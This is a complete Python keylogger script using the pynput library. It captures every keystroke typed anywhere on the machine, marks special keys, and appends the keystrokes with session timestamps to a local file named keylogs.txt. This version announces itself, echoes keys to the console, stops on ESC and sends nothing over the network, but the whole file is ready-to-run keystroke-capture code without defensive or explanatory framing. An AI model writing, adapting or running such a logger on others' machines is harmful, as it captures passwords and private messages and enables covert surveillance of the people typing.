from datetime import datetime
from pynput.keyboard import Key, Listener

LOG_FILE = "keylogs.txt"

def write_log(text):
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(text)

def on_press(key):
    try:
        char = key.char
        print(f"Pressed: {char}")
        write_log(char)
    except AttributeError:
        print(f"Special key: {key}")
        if key == Key.space:
            write_log(" ")
        elif key == Key.enter:
            write_log("\n")
        elif key == Key.tab:
            write_log("\t")
        else:
            write_log(f" [{key.name}] ")

def on_release(key):
    if key == Key.esc:
        print("\n[!] Escape pressed. Stopping listener...")
        write_log(f"\n--- Session ended at {datetime.now()} ---\n")
        return False

if __name__ == "__main__":
    print("[*] Keylogger started. Type anywhere. Press ESC to stop.")
    write_log(f"\n--- Session started at {datetime.now()} ---\n")
    with Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()
